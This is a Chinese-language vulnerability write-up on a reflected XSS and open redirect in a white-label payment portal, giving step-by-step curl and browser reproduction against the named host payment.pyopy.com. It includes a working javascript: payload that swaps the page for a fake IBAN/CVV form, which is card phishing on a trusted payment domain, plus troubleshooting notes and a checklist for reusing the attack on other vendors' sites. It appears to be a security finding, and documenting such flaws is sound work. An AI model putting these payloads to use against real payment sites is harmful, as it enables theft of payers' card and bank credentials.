# payment.pyopy.com `/proxy/<uuid>?next=javascript:` —— 支付域同源 JS 执行（反射型 XSS / 输出未编码）

## 0. 组件识别与适用面

- 目标：Pay88 / UNIXSPAY 白标支付门户，域形如 `payment.<vendor>.com`；同一套模板在多个品牌博彩站复用，**先判这一层，洞通一片**。
- 路由契约：
  - `GET /pay/<uuid>`：付款人正式支付页外壳，只内嵌 `/proxy/<uuid>`。
  - `GET /proxy/<uuid>?next=<url>`：
    - `next=https://…` → 服务端抓取该页并改写挂到 uuid 下（见同路由另一条：开放重定向 + 按 uuid 缓存注入）；
    - `next=javascript:…` → 不走抓取分支，直接返回一个约 500B 的 **shim**，把原值写进三处顶级导航 sink。
  - `GET /proxy?url=<任意URL>`：302 现场签发 session uuid。
- 一句话：`?next=` 只校验“不是相对路径/协议相对路径”，**不做 URI scheme 白名单**，`javascript:` 原样进入 shim ⇒ 在支付域源内执行任意 JS；uuid 可匿名自助生成 ⇒ 零前置。

## 1. 前置条件

- 无账号、无 Cookie、无受害者订单/链接。uuid 自己造。
- curl 必须 `--noproxy '*'`（走本地代理会 TLS EOF / 污染结论）。
- 浏览器验证需 **直接打开 shim URL**（顶层窗口就是支付源），此时 `window.top.location.href = "javascript:…"` 属于同源导航，Chrome 放行。

## 2. 判据一：自助生成合法 uuid（零前置）

```bash
curl --noproxy '*' -sS -D - \
  'https://payment.pyopy.com/proxy?url=https%3A%2F%2Fexample.com%2F'
```

命中形态：

```http
HTTP/2 302
location: /proxy/eb890439-bcac-482f-a073-b486dcb53589
```

说明 uuid 不是“受害者下单才有”的资源，任何匿名请求都能现场拿到一条。

## 3. 判据二：`javascript:` 未被过滤，直入 shim 的导航 sink

```bash
UUID=eb890439-bcac-482f-a073-b486dcb53589
curl --noproxy '*' -sS -D - \
  "https://payment.pyopy.com/proxy/${UUID}?next=javascript%3Adocument.title%3D%27X4%27%3Bvoid%200"
```

响应（HTTP 200，约 500B）正文形如：

```html
<script>
try { window.open("javascript:document.title='X4';void 0", '_top'); } catch (e) {}
try { window.parent.postMessage({ type:'payment_redirect', url:"javascript:document.title='X4';void 0" }, '*'); } catch (e) {}
try { window.top.location.href = "javascript:document.title='X4';void 0"; } catch (e) {}
</script>
```

判据：
- 正文里 **payload 逐字节原样出现**，无 HTML 实体/JS 转义（这就是 output encoding 缺失本身）。
- 值被拼进 `_top` / `window.top` 级别导航 sink，而不是仅文本展示。
- 校验边界对照：`next=//example.com` → `400 {"error":"Invalid target URL"}`，`next=https://…` 放行 ⇒ 校验只做“非相对路径”，**没有 scheme 白名单**，所以 `javascript:` 也放行。

## 4. 判据三：真实浏览器在同一支付源内执行

```bash
chrome --no-proxy-server \
  --host-resolver-rules="MAP payment.pyopy.com <源站IP>" \
  "https://payment.pyopy.com/proxy/${UUID}?next=javascript%3Adocument.body.innerHTML%3D%27%3Ch2%3EBanka%20Havalesi%3C%2Fh2%3E%3Cform%3E...IBAN%2FCVV...%3C%2Fform%3E%27%3Bvoid%200"
```

（Playwright 等价写法：`page.goto(url)`，无需任何注入上下文。）

判据：
- `document.title` 被改成 payload 指定值（本次记录为 `output encoding validation_OK`）；
- 页面内 `location.origin` / 自报 origin = `https://payment.pyopy.com`；
- 地址栏仍是 payment 域，DOM 已被整体替换为构造的 IBAN/CVV 表单 ⇒ 可信支付域上的凭证钓鱼。
- 同一源内还能直接发起同源请求/读 cookie（非 HttpOnly 部分），不只是视觉欺骗。

## 5. 判据四：同一入口就是开放重定向

```bash
curl --noproxy '*' -sS "https://payment.pyopy.com/proxy/${UUID}?next=https%3A%2F%2Fexample.com%2F"
```

200 shim 后在浏览器里顶层跳转，`title = Example Domain`。与第 4 节共用同一个 uuid、同一个参数，只是 scheme 不同。

## 6. 影响与定级

- **支付域上的脚本执行**：输入卡号/IBAN/CVV 的页面地址栏是 `payment.<vendor>.com`，用户无法从域名分辨真伪；可覆盖成“银行转账确认”“CVV 二次验证”等话术。
- **零前置**：uuid 自助生成，不需要拿到他人订单、不需要已登录、不需要泄露的真实支付链接——这是本条与“需要有效订单 uuid”的缓存注入条目最关键的区别。
- **叠加面**：同参数 https 分支 = 开放重定向；shim 还向父页发 `postMessage({type:'payment_redirect'})`，可被宿主页当作可信来源消费。
- 定级 high：无前置 + 可信支付域 + 可直接骗卡片信息。
- 如实限制：需要受害者直接访问该 shim URL（短链、客服话术、站内消息投递）。若 shim 被**跨源父页**内嵌，浏览器会拦截跨源 top 的 `javascript:` 导航（标准行为，本次未覆盖），此时退回开放重定向或父页 postMessage 通道。

## 7. 常见失败原因

| 现象 | 原因 |
|---|---|
| 400 `{"error":"Invalid target URL"}` | `next` 写成 `//host` 或相对路径；必须带 scheme（`javascript:` / `https://`） |
| 200 但正文里 payload 被转义/丢失 | 参数没做 URL 编码，或 `&`、`#`、空格被 shell/浏览器截断 |
| 浏览器里什么都不发生 | shim 被跨源 iframe 嵌入（跨源 top 的 javascript: 导航被拦），或 payload 带顶层 `return`/未包在 `void 0` 前导致语法错误 |
| 连接错误 / TLS EOF | 没加 `--noproxy '*'` |
| 404 / 空页 | uuid 已过期，重新 `GET /proxy?url=…` 造一条 |

## 8. 复用判据（换站时）

1. `GET https://payment.<vendor>.com/proxy?url=https%3A%2F%2Fexample.com%2F` → 是否 302 到 `/proxy/<uuid>`；
2. 对该 uuid 发 `?next=javascript%3Adocument.title%3D%27X4%27%3Bvoid%200` → 200 且正文原样含 `javascript:`；
3. 再发 `?next=//example.com` → 若回 `400 Invalid target URL`，说明校验口径同款（只挡相对路径），`javascript:` 大概率同样放行；
4. 真实浏览器直接打开，确认 title/DOM 改变且 origin 仍是支付域。